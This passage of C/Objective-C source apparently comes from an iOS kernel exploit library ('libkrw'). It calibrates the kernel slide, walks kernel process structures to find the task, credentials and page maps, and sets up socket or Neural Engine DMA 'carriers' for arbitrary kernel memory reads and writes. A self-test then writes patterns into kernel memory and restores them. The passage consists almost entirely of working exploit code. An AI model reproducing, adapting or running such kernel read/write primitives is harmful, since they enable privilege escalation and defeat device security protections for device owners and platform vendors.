        krw_progress(0.70, "Calibrating kernel base");
        int calibrated = 0, lastCalErr = -10, tried = 0;
        for (int ci = 0; ci < candN; ci++) {
            uint64_t cand = candList[ci];
            uint64_t sb = staticBase + cand;
            uint64_t fb = filesetBase + cand;
            uint64_t out80 = 0;
            krw_log("[libkrw] cal static=0x%llx fileset=0x%llx candidate=%d/%d slide=0x%llx",
                    (unsigned long long)sb, (unsigned long long)fb, ci + 1, candN,
                    (unsigned long long)cand);
            if (krw_read_once_raw(sb, &out80)) {
                krw_always_log("[libkrw] cal candidate 0x%llx static read failed",
                               (unsigned long long)cand);
                lastCalErr = -8; tried++; continue;
            }
            C = out80 - KRW_HEADER_MAGIC;
            krw_log("[libkrw] cal out80=0x%llx C=0x%llx",(unsigned long long)out80,(unsigned long long)C);
            gCtx.C = C; gCtx.ready = 1;
            gCtx.slide = cand; gCtx.kernel_base = filesetBase + cand;
            uint64_t vf = 0;
            if (kread64(fb, &vf) == 0 && vf == KRW_HEADER_MAGIC) {
                slide = cand; calibrated = 1; tried++; break;
            }
            gCtx.ready = 0;
            krw_always_log("[libkrw] cal candidate 0x%llx mismatch vf=0x%llx",
                           (unsigned long long)cand, (unsigned long long)vf);
            lastCalErr = -10; tried++;
        }
        if (!calibrated) {
            krw_always_log("[libkrw] KRW_ERROR CALIBRATION_FAIL code=%d candidates=%d",
                           lastCalErr, tried);
            return lastCalErr;
        }
        gCtx.slide = slide; gCtx.kernel_base = filesetBase + slide; gCtx.ready = 1;
        krw_slide_cache_store(slide, C);
        krw_always_log("[libkrw] SLIDE_CACHE STORED slide=0x%llx C=0x%llx", (unsigned long long)slide, (unsigned long long)C);
    }
    if (gKrwCancelRequested) return -99;
    // ksafe snapshot: kernel image plus every page successfully read/observed
    // during init/RemoteCall (populated by krw_ksafe_note in kread64).
    krw_ksafe_add_range(gProfileExtra.static_kernel_base + gCtx.slide,
                        gProfileExtra.static_kernel_base + gCtx.slide + gProfileExtra.image_size);
    krw_progress(0.78, "Walking kernel process list");
    uint64_t proc=0, task=0, proc_ro=0, ucred=0, vm_map=0, pmap=0;
    int fr = krw_find_proc_profile(&proc, &task, &proc_ro, &ucred, &vm_map, &pmap);
    if (fr) { gCtx.ready=0; krw_always_log("[libkrw] KRW_ERROR PROC_FAIL code=%d", fr); return -11; }
    // Full context verification: proc_ro -> task must point back to the task
    // we selected, and vm_map/pmap must be canonical kernel pointers.  Reject
    // a wrong profile/walk before any carrier or write happens.
    {
        int verifyOk = 1;
        if (!krw_is_kptr(proc) || !krw_is_kptr(task)) verifyOk = 0;
        if (off_proc_ro_pr_task && krw_is_kptr(proc_ro)) {
            uint64_t backTask = 0;
            if (kread64(proc_ro + off_proc_ro_pr_task, &backTask) != 0) verifyOk = 0;
            else {
                uint64_t bt = lara_profile_is_wide_va() ? lara_profile_preserve_ptr(backTask) : backTask;
                uint64_t t = lara_profile_is_wide_va() ? lara_profile_preserve_ptr(task) : task;
                if (lara_profile_normalize_ptr(bt) != lara_profile_normalize_ptr(t)) {
                    krw_always_log("[libkrw] CONTEXT_VERIFY proc_ro->task mismatch back=0x%llx task=0x%llx",
                                   (unsigned long long)backTask, (unsigned long long)task);
                    verifyOk = 0;
                }
            }
        }
        if (!krw_is_kptr(vm_map) || !krw_is_kptr(pmap)) verifyOk = 0;
        if (!verifyOk) {
            gCtx.ready = 0;
            krw_always_log("[libkrw] KRW_ERROR CONTEXT_VERIFY_FAIL proc=0x%llx task=0x%llx proc_ro=0x%llx ucred=0x%llx vm_map=0x%llx pmap=0x%llx",
                           (unsigned long long)proc, (unsigned long long)task,
                           (unsigned long long)proc_ro, (unsigned long long)ucred,
                           (unsigned long long)vm_map, (unsigned long long)pmap);
            return -12;
        }
        krw_always_log("[libkrw] CONTEXT_VERIFY PASS proc=0x%llx task=0x%llx proc_ro=0x%llx",
                       (unsigned long long)proc, (unsigned long long)task, (unsigned long long)proc_ro);
    }
    gCtx.proc=proc; gCtx.task=task; gCtx.proc_ro=proc_ro; gCtx.ucred=ucred;
    gCtx.vm_map=vm_map; gCtx.pmap=pmap;
    gCtx.kernel_pmap=0; gCtx.kp_tte=0; gCtx.kp_ttep=0; gCtx.kp_delta=0;
    gCtx.pa_ucred=0; gCtx.pa_proc_ro=0;
    gCtx.cap_mode=0;
    if (gKrwCancelRequested) return -99;
    static int gAtexitRegistered = 0;
    if (!gAtexitRegistered) { atexit(krw_atexit_cleanup); gAtexitRegistered = 1; }
    krw_progress(0.88, "Setting up socket carrier");
    int sockRc = krw_socket_setup();
    int hwMte = krw_hw_mte_enabled();
    if (sockRc != 0) {
        if (hwMte) {
            // MTE/42-bit targets: no socket/PTOV required. Keep the ANE
            // backend active and run the validated ANE-direct F2 read/write
            // models (sel0 read / 23-op x20 write + exact writes) with the
            // sealed template catalog verified above.
            gKrwMteDegraded = 1;
            krw_always_log("[libkrw] MTE_ANE_DIRECT_FALLBACK sockRc=%d (ANE-direct read/write models active; sealed templates verified)", sockRc);
            (void)tb_select_mode("mte-carrier-failed");
        } else {
            krw_always_log("[libkrw] SOCKET_CARRIER not active rc=%d (continuing with ANE backend)", sockRc);
            if (lara_profile_is_wide_va()) (void)tb_select_mode("wide-va-carrier-failed");
        }
    } else {
        if (hwMte) {
            // A19/MTE: release ANE backend and latch carrier-only mode so no
            // further ANE DMA model loads can touch MTE-tagged kernel state.
            krw_unload_op_model();
            krw_unload_benign_model();
            if (gConn != MACH_PORT_NULL) { IOServiceClose(gConn); gConn = MACH_PORT_NULL; }
            gDaemonConn = nil;
            gANEClient = nil;
            gKeep = nil;
            gLastModel = nil; gLastExt = nil;
            gTpl21 = nil; gTpl23 = nil;
            gKrwMteCarrierOnly = 1;
            if (gLzMap != MAP_FAILED) {
                munmap(gLzMap, gLzSize);
                gLzMap = MAP_FAILED;
            }
            if (gLzFd >= 0) { close(gLzFd); gLzFd = -1; }
            if (gLzPath[0]) { unlink(gLzPath); gLzPath[0] = 0; }
            krw_always_log("[libkrw] ANE backend released (socket carrier active, MTE-safe)");
            krw_always_log("[libkrw] MTE_SCRUB after ANE release: templates/leak mappings released; carrier-only mode");
        } else {
            // Non-MTE: keep the ANE backend available so the socket carrier can
            // be restored after a background suspend/close (krw_ptov_init and
            // krw_socket_setup need kernel reads before the carrier is active).
            krw_always_log("[libkrw] ANE backend retained (non-MTE; enables carrier resume after background)");
        }
    }
    gInited=1;
    krw_progress(0.95, "Running kernel R/W self-test");
    krw_log("[libkrw] init done in %.1f ms",(krw_now()-t_init0)*1000.0);
    krw_log("[libkrw] init ok slide=0x%llx C=0x%llx proc=0x%llx task=0x%llx proc_ro=0x%llx ucred=0x%llx pmap=0x%llx",
            (unsigned long long)gCtx.slide,(unsigned long long)gCtx.C,(unsigned long long)gCtx.proc,(unsigned long long)gCtx.task,
            (unsigned long long)gCtx.proc_ro,(unsigned long long)gCtx.ucred,(unsigned long long)gCtx.pmap);
    return 0;
}

void krw_fini(void) {
    krw_socket_close();
    if (gSockActive) {
        // Retained carrier: cleanup was incomplete (queue restore failed).
        // Keep the context alive so the next init/deinit can retry instead of
        // clearing gInited/gCtx underneath a live socket carrier (#94).
        krw_always_log("[libkrw] FINI_RETAINED carrier active; context retained for retry");
        return;
    }
    krw_unload_op_model();
    krw_unload_benign_model();
    krw_lz_teardown();
    krw_squeeze_release();
    if (gConn!=MACH_PORT_NULL) { IOServiceClose(gConn); gConn=MACH_PORT_NULL; }
    gKeep=nil; gDaemonConn=nil; gANEClient=nil; gUseCloneTransport=0; gCloneTransportAvailable=0; gCloneArch[0]=0; gCloneToken[0]=0; gTpl21=nil; gTpl23=nil;
    gLastModel=nil; gLastExt=nil; gOpModel=nil; gOpExt=nil; gBenignModel=nil; gBenignExt=nil;
    if (gLeakRsrc) { free(gLeakRsrc); gLeakRsrc=NULL; }
    if (gLeakBuf) { free(gLeakBuf); gLeakBuf=NULL; }
    if (gSlideCnt) { free(gSlideCnt); gSlideCnt=NULL; }
    if (gSlideMask) { free(gSlideMask); gSlideMask=NULL; }
    gSlideCount = 0;
    krw_cleanup_stale_files();
    gInited=0; gCtx.ready=0;
}

const krw_ctx_t *krw_ctx(void) { return &gCtx; }

// ---------------------------------------------------------------------------
// Self-test
// ---------------------------------------------------------------------------
int krw_selftest(void) {
    if (!gInited) { printf("[selftest] not initialized\n"); return -1; }
    printf("[selftest] slide=0x%llx kbase=0x%llx C=0x%llx carrier=%s\n",
           (unsigned long long)gCtx.slide,(unsigned long long)gCtx.kernel_base,(unsigned long long)gCtx.C,
           krw_stable_carrier_active() ? "socket" : "ane");
    printf("[selftest] proc=0x%llx task=0x%llx proc_ro=0x%llx ucred=0x%llx vm_map=0x%llx pmap=0x%llx\n",
           (unsigned long long)gCtx.proc,(unsigned long long)gCtx.task,
           (unsigned long long)gCtx.proc_ro,(unsigned long long)gCtx.ucred,
           (unsigned long long)gCtx.vm_map,(unsigned long long)gCtx.pmap);
    uint64_t staticBase = gProfileExtra.static_kernel_base + gCtx.slide;
    uint64_t filesetBase = (gProfileExtra.static_kernel_base - 0x8000ULL) + gCtx.slide;
    uint64_t v=0;
    int r=kread64(staticBase,&v);
    printf("[selftest] kread64(staticBase=0x%llx) r=%d val=0x%llx expect=0x%llx %s\n",
           (unsigned long long)staticBase,r,(unsigned long long)v,(unsigned long long)KRW_HEADER_MAGIC,
           (r==0 && v==KRW_HEADER_MAGIC)?"PASS":"FAIL");
    r=kread64(filesetBase,&v);
    printf("[selftest] kread64(filesetBase=0x%llx) r=%d val=0x%llx expect=0x%llx %s\n",
           (unsigned long long)filesetBase,r,(unsigned long long)v,(unsigned long long)KRW_HEADER_MAGIC,
           (r==0 && v==KRW_HEADER_MAGIC)?"PASS":"FAIL");
    uint32_t v32=0; uint16_t v16=0; uint8_t v8=0;
    kread32(staticBase,&v32); kread16(staticBase,&v16); kread8(staticBase,&v8);
    printf("[selftest] kread32/16/8(staticBase)=0x%x/0x%x/0x%x\n",v32,v16,v8);
    uint64_t orig=0;
    uint64_t target=krw_scratch_proof_addr();
    if (!target) {
        printf("[selftest] signed-profile scratch cell unavailable\n");
        return -1;
    }
    r=kread64(target,&orig);
    printf("[selftest] scratch=0x%llx orig=0x%llx r=%d\n",
           (unsigned long long)target,(unsigned long long)orig,r);
    uint64_t pat=0x4141414141414141ULL;
    double t0=krw_now();
    r=kwrite64(target,pat);
    double t1=krw_now();
    uint64_t chk=0; kread64(target,&chk);
    printf("[selftest] kwrite64(scratch=0x%llx,0x%llx) r=%d verify=0x%llx %s dt=%.1fms\n",
           (unsigned long long)target,(unsigned long long)pat,r,(unsigned long long)chk,
           (r==0 && chk==pat)?"PASS":"FAIL",(t1-t0)*1000.0);
    t0=krw_now(); r=kwrite64(target,orig); t1=krw_now();
    chk=0; kread64(target,&chk);
    printf("[selftest] kwrite64 restore r=%d verify=0x%llx expect=0x%llx %s dt=%.1fms\n",
           r,(unsigned long long)chk,(unsigned long long)orig,(r==0 && chk==orig)?"PASS":"FAIL",(t1-t0)*1000.0);
    r=kwrite32(target+4,0x42424242U);
    uint32_t c32=0; kread32(target+4,&c32);
    printf("[selftest] kwrite32(scratch+4,0x42424242) r=%d verify=0x%x %s\n",r,c32,(r==0 && c32==0x42424242U)?"PASS":"FAIL");
    r=kwrite16(target+6,0x4343);
    uint16_t c16=0; kread16(target+6,&c16);
    printf("[selftest] kwrite16(scratch+6,0x4343) r=%d verify=0x%x %s\n",r,c16,(r==0 && c16==0x4343)?"PASS":"FAIL");
    r=kwrite8(target+7,0x44);
    uint8_t c8=0; kread8(target+7,&c8);
    printf("[selftest] kwrite8(scratch+7,0x44) r=%d verify=0x%x %s\n",r,c8,(r==0 && c8==0x44)?"PASS":"FAIL");
    r=kwrite64(target,orig);
    chk=0; kread64(target,&chk);
    printf("[selftest] final restore verify=0x%llx expect=0x%llx %s\n",(unsigned long long)chk,(unsigned long long)orig,(r==0 && chk==orig)?"PASS":"FAIL");
    t0=krw_now();
    for (int i=0;i<8;i++) kread64(staticBase,&v);
    t1=krw_now();
    printf("[selftest] kread64 latency avg=%.1fms (8 ops)\n",(t1-t0)*1000.0/8.0);
    t0=krw_now();
    kwrite64(target,pat); kwrite64(target,orig);
    t1=krw_now();
    printf("[selftest] kwrite64 latency avg=%.1fms (2 ops)\n",(t1-t0)*1000.0/2.0);
    printf("[selftest] done\n");
    return 0;
}
